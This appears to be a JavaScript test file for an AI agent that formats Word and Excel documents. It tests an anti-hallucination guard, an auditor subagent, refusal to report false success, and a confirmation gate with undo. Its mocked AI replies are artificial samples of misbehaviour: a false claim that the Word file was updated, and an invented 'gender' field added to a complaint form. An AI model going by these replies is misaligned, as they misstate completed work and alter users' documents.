  assert.ok(replacedHtml.includes("text-align:left; text-indent:0"));
  assert.ok(replacedHtml.includes("Người làm đơn"));
});

test("OfficeAgentTools - write_range_data gọi applyReplaceDocument khi mode='replaceDocument'", async () => {
  let calledDocText = "";
  let calledMode = "";
  const mockWordAdapter = {
    applyReplaceDocument: async (text) => {
      calledDocText = text;
      calledMode = "replaceDocument";
      return { success: true, action: "replaceDocument" };
    }
  };

  const res = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "word",
    mode: "replaceDocument",
    text: "```html\n<div>Nội dung chuẩn hóa</div>\n```"
  }, { wordEditAdapter: mockWordAdapter });

  assert.equal(res.success, true);
  assert.equal(res.action, "replaceDocument");
  assert.equal(calledMode, "replaceDocument");
  assert.equal(calledDocText, "<div>Nội dung chuẩn hóa</div>", "Phải bóc tách markdown code block");
});

test("OfficeAgentLoop - Anti-Hallucination Guard chặn mô hình dừng khi chưa gọi tool nào và yêu cầu ghi vào Word", async () => {
  let turnCounter = 0;
  let systemWarningReceived = false;

  const mockAiCaller = async (messages, tools) => {
    turnCounter++;
    if (turnCounter === 1) {
      // Turn 1: Mô hình ảo tưởng chỉ trả text và code HTML vào chat mà KHÔNG gọi tool
      return {
        text: "<div align='right'>*Người làm đơn*</div>\n(Nội dung trên đã được cập nhật trực tiếp vào file Word hiện tại).",
        toolCalls: []
      };
    }

    if (turnCounter === 2) {
      // Turn 2: Kiểm tra mô hình đã nhận cảnh báo can thiệp hệ thống
      const lastMsg = messages[messages.length - 1];
      if (lastMsg && lastMsg.role === "system" && lastMsg.content.includes("CHƯA GỌI BẤT KỲ CÔNG CỤ NÀO")) {
        systemWarningReceived = true;
      }

      // Mô hình tuân thủ và gọi write_range_data với mode replaceDocument
      return {
        text: "Tôi tiến hành ghi đè toàn bộ tài liệu Word với nội dung chuẩn hóa.",
        toolCalls: [
          {
            id: "call_replace_doc",
            name: "write_range_data",
            args: {
              host: "word",
              mode: "replaceDocument",
              text: "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM\nĐộc lập – Tự do – Hạnh phúc\nĐƠN KHIẾU NẠI"
            }
          }
        ]
      };
    }

    // Turn 3: Hoàn tất sau khi tool đã chạy thành công
    return {
      text: "Đã hoàn thành chuẩn hóa toàn bộ tài liệu Word thực sự.",
      toolCalls: []
    };
  };

  let replacedInWord = false;
  const mockWordRun = async (batch) => {
    return batch({
      document: {
        body: {
          insertHtml: () => { replacedInWord = true; return {}; },
          insertText: () => { replacedInWord = true; return {}; }
        }
      },
      sync: async () => {}
    });
  };

  const loopRes = await OfficeAgentLoop.runAgentLoop({
    userGoal: "chỉnh sửa văn bản định dạng những chỗ bị lỗi cho tôi nhé",
    host: "word",
    aiCaller: mockAiCaller,
    contextOptions: { run: mockWordRun }
  });

  assert.equal(systemWarningReceived, true, "Hệ thống phải can thiệp cảnh báo khi AI chưa gọi tool");
  assert.equal(loopRes.success, true);
  assert.equal(loopRes.completed, true);
  assert.equal(loopRes.turns, 3);
  assert.equal(replacedInWord, true, "Nội dung phải thực sự được ghi vào Word");
  assert.ok(loopRes.actionsTaken.length >= 1);
});

test("OfficeAgentLoop - Auto-Apply Safety Net tự động cứu nguy ghi vào Word nếu mô hình vẫn không chịu gọi tool", async () => {
  let docWritten = false;
  const stubbornAi = async () => {
    // Luôn chỉ trả text HTML mà không gọi tool
    return {
      text: "<div>CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM</div>\n(Nội dung trên đã được cập nhật trực tiếp vào file Word hiện tại).",
      toolCalls: []
    };
  };

  const mockWordRun = async (batch) => {
    return batch({
      document: {
        body: {
          insertHtml: () => { docWritten = true; return {}; },
          insertText: () => { docWritten = true; return {}; }
        }
      },
      sync: async () => {}
    });
  };

  const res = await OfficeAgentLoop.runAgentLoop({
    userGoal: "định dạng văn bản cho tôi",
    host: "word",
    aiCaller: stubbornAi,
    contextOptions: { run: mockWordRun }
  });

  assert.equal(res.success, true);
  assert.equal(res.completed, true);
  assert.equal(docWritten, true, "Safety Net phải tự động áp dụng nội dung vào Word");
  assert.equal(res.actionsTaken.length, 1);
});

test("OfficeAgentTools - write_range_data và execute_office_script tự động chạy auditWordLayout và lintAndFixWordDocument trên Word", async () => {
  const WordEditAdapter = require("../src/wordEditAdapter");

  // 1. Kiểm tra với write_range_data khi có đoạn bị toạc chữ Justified & sai font
  const pStretched = {
    text: "Kết quả khám sức khỏe của tôi như sau: ........................................................",
    alignment: "Justified",
    paragraphFormat: { alignment: "Justified", firstLineIndent: 12 },
    font: { name: "Calibri", color: "#333333" }
  };

  const mockWordRun = async (batch) => {
    const context = {
      document: {
        body: {
          insertHtml: () => ({}),
          insertText: () => ({}),
          paragraphs: {
            items: [pStretched],
            load: () => {}
          },
          tables: {
            items: [],
            load: () => {}
          }
        }
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const writeRes = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "word",
    mode: "replaceDocument",
    text: "Kết quả khám sức khỏe của tôi như sau: ........................................................"
  }, { run: mockWordRun, wordEditAdapter: WordEditAdapter });

  assert.equal(writeRes.success, true);
  assert.ok(writeRes.audit);
  assert.equal(writeRes.audit.clean, true);
  assert.equal(pStretched.paragraphFormat.alignment, "Left");
  assert.equal(pStretched.font.name, "Times New Roman");

  // 2. Kiểm tra với execute_office_script khi script để lại đoạn bị toạc chữ Justified
  const pScriptBroken = {
    text: "quân sự tại: ........................................................",
    alignment: "Justified",
    paragraphFormat: { alignment: "Justified" },
    font: { name: "Aptos" }
  };

  const mockScriptRun = async (batch) => {
    const context = {
      document: {
        body: {
          insertParagraph: () => pScriptBroken,
          paragraphs: {
            items: [pScriptBroken],
            load: () => {}
          },
          tables: {
            items: [],
            load: () => {}
          }
        }
      },
      sync: async () => {}
    };
    return batch(context);
  };

  const scriptRes = await OfficeAgentTools.executeAgentTool("execute_office_script", {
    host: "word",
    code: "var p = body.insertParagraph('quân sự tại: ....', 'End'); return { ok: true };"
  }, { run: mockScriptRun, wordEditAdapter: WordEditAdapter });

  assert.equal(scriptRes.success, true);
  assert.ok(scriptRes.audit);
  assert.equal(scriptRes.audit.clean, true);
  assert.ok(scriptRes.audit.fixedIssues.length > 0);
  assert.equal(pScriptBroken.paragraphFormat.alignment, "Left");
  assert.equal(pScriptBroken.font.name, "Times New Roman");
});

test("OfficeAgentLoop - phản hồi tự sửa dứt điểm khi layout audit báo selfCorrectionNeeded: true", async () => {
  let turnCounter = 0;
  let selfCorrectionReceived = false;
  let systemInterventionReceived = false;

  const mockAiCaller = async (messages, tools) => {
    turnCounter++;

    if (turnCounter === 1) {
      return {
        text: "Tôi thực thi script định dạng văn bản Word.",
        toolCalls: [
          {
            id: "call_word_1",
            name: "execute_office_script",
            args: {
              host: "word",
              code: "return { updated: true };"
            }
          }
        ]
      };
    }

    if (turnCounter === 2) {
      const lastToolMsg = messages[messages.length - 1];
      if (lastToolMsg && lastToolMsg.role === "tool" && lastToolMsg.content.includes("WORD_LAYOUT_ISSUES_DETECTED")) {
        selfCorrectionReceived = true;
      }
      // Giả lập mô hình cố gắng kết thúc mà chưa sửa lỗi
      return {
        text: "Đã định dạng xong tài liệu.",
        toolCalls: []
      };
    }

    if (turnCounter === 3) {
      const lastMsg = messages[messages.length - 1];
      if (lastMsg && lastMsg.role === "system" && lastMsg.content.includes("SELF-CORRECTION")) {
        systemInterventionReceived = true;
      }
      // Mô hình tuân thủ gọi write_range_data để sửa dứt điểm
      return {
        text: "Tôi sẽ gọi write_range_data để đồng bộ lại toàn bộ bố cục sạch sẽ.",
        toolCalls: [
          {
            id: "call_word_fix",
            name: "write_range_data",
            args: {
              host: "word",
              mode: "replaceDocument",
              text: "Nội dung đã được sửa sạch sẽ."
            }
          }
        ]
      };
    }

    return {
      text: "Đã tự sửa hoàn toàn lỗi toạc chữ và hoàn tất tài liệu Word.",
      toolCalls: []
    };
  };

  let auditCallCount = 0;
  const mockWordAdapter = {
    auditWordLayout: async () => {
      auditCallCount++;
      if (auditCallCount === 1) {
        return {
          isClean: false,
          issues: [{ type: "STRETCHED_JUSTIFIED_FIELD", message: "Đoạn chứa chấm bị Justified" }],
          stats: { stretchedJustifiedCount: 1 }
        };
      }
      return { isClean: true, issues: [], stats: {} };
    },
    lintAndFixWordDocument: async () => {
      // Giả lập lần đầu vẫn còn sót 1 lỗi để kích hoạt selfCorrectionNeeded
      return {
        success: true,
        fixedIssues: [],
        audit: {
          isClean: false,
          issues: [{ type: "STRETCHED_JUSTIFIED_FIELD", message: "Còn lỗi toạc chữ cần AI sửa lại nội dung" }],
          stats: { stretchedJustifiedCount: 1 }
        }
      };
    },
    applyReplaceDocument: async () => ({ success: true, action: "replaceDocument" })
  };

  const mockWordRun = async (batch) => batch({ document: { body: {} }, sync: async () => {} });

  const loopRes = await OfficeAgentLoop.runAgentLoop({
    userGoal: "chuẩn hóa đơn khiếu nại bị toạc chữ",
    host: "word",
    aiCaller: mockAiCaller,
    contextOptions: {
      run: mockWordRun,
      wordEditAdapter: mockWordAdapter
    }
  });

  assert.equal(selfCorrectionReceived, true);
  assert.equal(systemInterventionReceived, true);
  assert.equal(loopRes.success, true);
  assert.equal(loopRes.completed, true);
  assert.equal(loopRes.turns, 4);
  assert.ok(loopRes.finalMessage.includes("hoàn tất"));
});

test("OfficeAgentLoop - Dual-Agent Writer & Auditor phát hiện lỗi bịa trường và tự sửa lại đến khi đạt", async () => {
  let turns = 0;
  let auditEvents = [];
  const originalDoc = "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM\nĐộc lập – Tự do – Hạnh phúc\nĐƠN KHIẾU NẠI\nTôi là: ..... Sinh ngày: .....\nĐịa chỉ hiện tại: .....\nNgười làm đơn";

  let wordBodyText = "";
  const mockWordRun = async (batch) => {
    return batch({
      document: {
        body: {
          paragraphs: {
            load: () => {},
            items: wordBodyText ? wordBodyText.split("\n").map(line => ({ text: line, alignment: "Left", font: { name: "Times New Roman", size: 13 }, style: "Normal" })) : []
          },
          tables: { load: () => {}, items: [] },
          insertHtml: (html) => { wordBodyText = html.replace(/<[^>]+>/g, "\n"); return {}; },
          insertText: (text) => { wordBodyText = text; return {}; }
        }
      },
      sync: async () => {}
    });
  };

  const mockAiCaller = async (messages, toolsDecl) => {
    // Nếu không truyền tools -> Lượt gọi Subagent 2 (Auditor)
    if (!toolsDecl || toolsDecl.length === 0) {
      const auditorPrompt = messages[messages.length - 1].content;
      if (auditorPrompt.includes("Giới tính") || auditorPrompt.includes("HALLUCINATED_FIELDS")) {
        return {
          text: JSON.stringify({
            approved: false,
            score: 45,
            issues: ["Bịa thêm trường Giới tính không có trong bản gốc"],
            fixInstructions: "Xóa bỏ trường Giới tính và giữ nguyên các trường gốc."
          })
        };
      }
      return {
        text: JSON.stringify({
          approved: true,
          score: 98,
          issues: [],
          fixInstructions: ""
        })
      };
    }

    // Lượt gọi Subagent 1 (Writer)
    turns++;
    if (turns === 1) {
      // Lượt 1: Writer gọi tool ghi văn bản nhưng tự tiện thêm trường "Giới tính"
      return {
        text: "Tôi tiến hành định dạng lại văn bản.",
        toolCalls: [
          {
            id: "call_write_1",
            name: "write_range_data",
            args: {
              host: "word",
              mode: "replaceDocument",
              text: "CỘNG HÒA XÃ HỘI CHỦ NGHĨA VIỆT NAM\nĐộc lập – Tự do – Hạnh phúc\nĐƠN KHIẾU NẠI\nTôi là: ..... Giới tính: Nam Sinh ngày: .....\nĐịa chỉ hiện tại: .....\nNgười làm đơn"
            }
          }
        ]
      };
    }

    if (turns === 2) {
      // Lượt 2: Writer tưởng đã xong và định kết thúc -> Kích hoạt Subagent Auditor Vòng 1 (sẽ bị từ chối!)
      return {
        text: "Tôi đã định dạng xong văn bản.",
        toolCalls: []
      };
    }

    if (turns === 3) {
      // Lượt 3: Writer nhận phản hồi từ chối của Auditor và tự sửa lại bỏ "Giới tính"
      return {
        text: "Tôi đã xóa trường Giới tính theo yêu cầu của Auditor và giữ nguyên văn bản gốc.",
        toolCalls: [
          {
            id: "call_write_2",
            name: "write_range_data",
            args: {
              host: "word",
              mode: "replaceDocument",
              text: originalDoc
            }
          }
        ]
      };
    }

    // Lượt 4: Writer hoàn tất -> Subagent Auditor Vòng 2 kiểm tra lại và phê duyệt!
    return {
      text: "Đã hoàn thành chuẩn hóa toàn bộ văn bản được Auditor phê duyệt.",
      toolCalls: []
    };
  };

  const loopRes = await OfficeAgentLoop.runAgentLoop({
    userGoal: "định dạng lại biểu mẫu chuẩn đẹp cho tôi\n[TOÀN BỘ NỘI DUNG FILE WORD HIỆN TẠI]:\n" + originalDoc,
    host: "word",
    enableDualAgentAudit: true,
    maxAuditCycles: 2,
    originalText: originalDoc,
    aiCaller: mockAiCaller,
    contextOptions: { run: mockWordRun },
    onStep: (ev) => {
      if (ev.type && ev.type.startsWith("auditor_")) {
        auditEvents.push(ev);
      }
    }
  });

  assert.equal(loopRes.success, true);
  assert.equal(loopRes.completed, true);
  assert.ok(loopRes.auditReport, "Phải có báo cáo của Auditor");
  assert.equal(loopRes.auditReport.approved, true);
  assert.ok(auditEvents.some(e => e.type === "auditor_reject"), "Phải có sự kiện Auditor từ chối ở vòng 1");
  assert.ok(auditEvents.some(e => e.type === "auditor_pass"), "Phải có sự kiện Auditor phê duyệt ở vòng 2");
});

test("Việc 1 - OfficeAgentTools không báo thành công giả khi adapter trả về success: false", async () => {
  const failingAdapter = {
    applyUpdateExcelRange: async () => ({ success: false, error: "Vùng ô bị khóa bảo vệ" })
  };

  const res = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "excel",
    values: [[1, 2]]
  }, { excelAdapter: failingAdapter });

  assert.equal(res.success, false, "Phải trả về success: false khi adapter báo thất bại");
  assert.match(res.error, /thất bại|khóa/);
});

test("Việc 2 - ExcelEditAdapter inspectRange đọc đúng targetAddress trên sheet và báo lỗi nếu sheet không tồn tại", async () => {
  const ExcelEditAdapter = require("../src/excelEditAdapter");

  let requestedSheet = "";
  let requestedRange = "";
  const mockContext = {
    workbook: {
      worksheets: {
        getItem: (name) => {
          requestedSheet = name;
          if (name === "SheetChuaTonTai") {
            const err = new Error("ItemNotFound: Sheet does not exist");
            err.code = "ItemNotFound";
            throw err;
          }
          return {
            name: name,
            load: () => {},
            getRange: (addr) => {
              requestedRange = addr;
              return {
                address: name + "!" + addr,
                rowCount: 2,
                columnCount: 1,
                values: [["#VALUE!"], [100]],
                formulas: [["=A1+B1"], ["100"]],
                load: () => {}
              };
            }
          };
        }
      }
    },
    sync: async () => {}
  };

  // 1. Đọc đúng sheet và targetAddress
  const resValid = await ExcelEditAdapter.inspectRange("B2:B3", "DataSheet", { run: async (cb) => cb(mockContext) });
  assert.equal(resValid.success, true);
  assert.equal(resValid.sheetName, "DataSheet");
  assert.equal(requestedSheet, "DataSheet");
  assert.equal(requestedRange, "B2:B3");
  assert.equal(resValid.hasErrors, true);
  assert.equal(resValid.errorCells.length, 1);
  assert.equal(resValid.errorCells[0].error, "#VALUE!");

  // 2. Không tồn tại sheet: báo lỗi rõ ràng, không âm thầm fallback
  const resMissing = await ExcelEditAdapter.inspectRange("A1", "SheetChuaTonTai", { run: async (cb) => cb(mockContext) });
  assert.equal(resMissing.success, false);
  assert.match(resMissing.error, /không tồn tại/i);
});

test("Việc 3 - ExcelEditAdapter applyStandardFormatExcel giới hạn đúng targetAddress và cleanSpaces mặc định false", async () => {
  const ExcelEditAdapter = require("../src/excelEditAdapter");

  let formattedAddress = "";
  let autofitCalled = false;
  const mockTargetRange = {
    address: "B5:C10",
    rowCount: 6,
    columnCount: 2,
    values: [["  Nguyễn  Văn A  ", "  TP.HCM  "]],
    formulas: [["  Nguyễn  Văn A  ", "  TP.HCM  "]],
    format: {
      font: { name: "", size: 0 },
      fill: { color: "" },
      autofitColumns: () => { autofitCalled = true; },
      autofitRows: () => {}
    },
    load: () => {}
  };

  const mockContext = {
    workbook: {
      worksheets: {
        getActiveWorksheet: () => ({
          getRange: (addr) => {
            formattedAddress = addr;
            return mockTargetRange;
          },
          getUsedRange: () => {
            throw new Error("Không được chạm vào usedRange khi đã có targetAddress");
          }
        })
      }
    },
    sync: async () => {}
  };

  // Mặc định: cleanSpaces = false, không chạm usedRange
  const res = await ExcelEditAdapter.applyStandardFormatExcel({
    targetAddress: "B5:C10",
    fontName: "Arial"
  }, { run: async (cb) => cb(mockContext) });

  assert.equal(res.success, true);
  assert.equal(formattedAddress, "B5:C10");
  assert.equal(res.scope, "targetAddress");
  assert.equal(res.cleanedCells, 0, "cleanSpaces phải mặc định false và không tự ý sửa dữ liệu ô");
  assert.equal(mockTargetRange.values[0][0], "  Nguyễn  Văn A  ", "Không được xóa khoảng trắng khi cleanSpaces=false");
  assert.equal(autofitCalled, false, "Không được tự động autofit nếu không yêu cầu");
});

test("Việc 4 - Confirmation Gate chặn thay thế toàn bộ Word khi người dùng Hủy và Undo khôi phục snapshot", async () => {
  const WordEditAdapter = require("../src/wordEditAdapter");
  let wordApiCalled = false;

  const mockWordRun = async (cb) => {
    return cb({
      document: {
        body: {
          text: "Văn bản gốc ban đầu của người dùng.",
          load: () => {},
          insertHtml: () => { wordApiCalled = true; },
          insertText: () => { wordApiCalled = true; }
        }
      },
      sync: async () => {}
    });
  };

  // 1. Trường hợp người dùng bấm Hủy -> Tuyệt đối không gọi Office API
  const cancelRes = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "word",
    mode: "replaceDocument",
    text: "Nội dung muốn ghi đè"
  }, {
    wordEditAdapter: WordEditAdapter,
    run: mockWordRun,
    requestUserConfirmation: async () => false // Người dùng bấm Hủy
  });

  assert.equal(cancelRes.success, false);
  assert.equal(cancelRes.cancelled, true);
  assert.equal(wordApiCalled, false, "Tuyệt đối không được gọi Office API khi người dùng đã Hủy");

  // 2. Trường hợp người dùng Xác nhận -> Thực thi và lưu snapshot
  wordApiCalled = false;
  const confirmRes = await OfficeAgentTools.executeAgentTool("write_range_data", {
    host: "word",
    mode: "replaceDocument",
    text: "Nội dung mới đã được người dùng duyệt"
  }, {
    wordEditAdapter: WordEditAdapter,
    run: mockWordRun,
    requestUserConfirmation: async () => true // Người dùng bấm Xác nhận
  });

  assert.equal(confirmRes.success, true);
  assert.equal(wordApiCalled, true);
  const snap = WordEditAdapter.getLastDocumentSnapshot();
  assert.ok(snap, "Phải lưu snapshot trước khi thay thế");
  assert.equal(snap.text, "Văn bản gốc ban đầu của người dùng.");

  // 3. Hoàn tác lần thay thế này (Undo)
  let restoredContent = "";
  const mockRestoreRun = async (cb) => {
    return cb({
      document: {
        body: {
          text: "Nội dung mới đã được người dùng duyệt",
          load: () => {},
          insertHtml: (html) => { restoredContent = html; },
          insertText: (txt) => { restoredContent = txt; }
        }
      },
      sync: async () => {}
    });
  };

  const undoRes = await WordEditAdapter.undoLastDocumentReplace({ run: mockRestoreRun });
  assert.equal(undoRes.success, true);
  assert.equal(undoRes.action, "restoreDocumentSnapshot");
  assert.match(restoredContent, /Văn bản gốc ban đầu của người dùng/);
});




